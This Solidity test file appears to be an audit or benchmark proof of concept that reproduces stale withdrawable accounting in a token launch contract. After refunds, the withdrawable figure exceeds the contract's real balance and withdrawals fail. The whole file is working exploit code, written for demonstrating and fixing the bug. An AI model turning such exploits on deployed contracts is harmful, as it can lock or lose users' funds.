// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import "../../src/Launch.sol";
import "../../src/Types.sol";

contract Exploit_455_L04_r1 is ExhibitHarness {
    bytes32 constant WINNER_ID = keccak256("winner");
    bytes32 constant LOSER1_ID = keccak256("loser1");
    bytes32 constant LOSER2_ID = keccak256("loser2");

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        _setupLaunchGroup();

        address user3 = address(7);
        vm.prank(admin.addr);
        currency.transfer(user3, 1000 * 10 ** launch.tokenDecimals());

        _participate(user1, WINNER_ID, bytes32(uint256(1)));
        _participate(user2, LOSER1_ID, bytes32(uint256(2)));
        _participate(user3, LOSER2_ID, bytes32(uint256(3)));

        _finalizeWinner(WINNER_ID);
        _completeGroup();

        vm.prank(testWithdrawalAddress);
        bool okBefore = _probe(
            "withdraw",
            address(launch),
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), 1)
        );
        assertTrue(okBefore, "before probe failed");

        _attacker(user2);
        _attacker(operator);

        _claimRefund(user2, LOSER1_ID, bytes32(uint256(2)));
        _batchRefund(LOSER2_ID);

        uint256 remaining = launch.getWithdrawableAmountByCurrency(address(currency));
        vm.prank(testWithdrawalAddress);
        bool okAfter = _probe(
            "withdraw",
            address(launch),
            abi.encodeWithSelector(Launch.withdraw.selector, address(currency), remaining)
        );
        assertFalse(okAfter, "after probe should fail due to stale withdrawable accounting");

        uint256 withdrawable = launch.getWithdrawableAmountByCurrency(address(currency));
        uint256 balance = currency.balanceOf(address(launch));
        assertGt(withdrawable, balance, "withdrawable should exceed actual balance");
    }

    function _participate(address user, bytes32 participationId, bytes32 userId) private {
        uint256 tokenAmount = 1000 * 10 ** launch.tokenDecimals();
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: user,
            tokenAmount: tokenAmount,
            currency: address(currency),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        uint256 amount = _getCurrencyAmount(testLaunchGroupId, address(currency), tokenAmount);
        vm.startPrank(user);
        currency.approve(address(launch), amount);
        launch.participate(req, sig);
        vm.stopPrank();
    }

    function _finalizeWinner(bytes32 participationId) private {
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = participationId;
        vm.prank(operator);
        launch.finalizeWinners(testLaunchGroupId, ids);
    }

    function _completeGroup() private {
        vm.prank(manager);
        launch.setLaunchGroupStatus(testLaunchGroupId, LaunchGroupStatus.COMPLETED);
    }

    function _claimRefund(address user, bytes32 participationId, bytes32 userId) private {
        ClaimRefundRequest memory req = ClaimRefundRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: testLaunchGroupId,
            launchParticipationId: participationId,
            userId: userId,
            userAddress: user,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _signRequest(abi.encode(req));
        vm.prank(user);
        launch.claimRefund(req, sig);
    }

    function _batchRefund(bytes32 participationId) private {
        bytes32[] memory ids = new bytes32[](1);
        ids[0] = participationId;
        vm.prank(operator);
        launch.batchRefund(testLaunchGroupId, ids);
    }
}
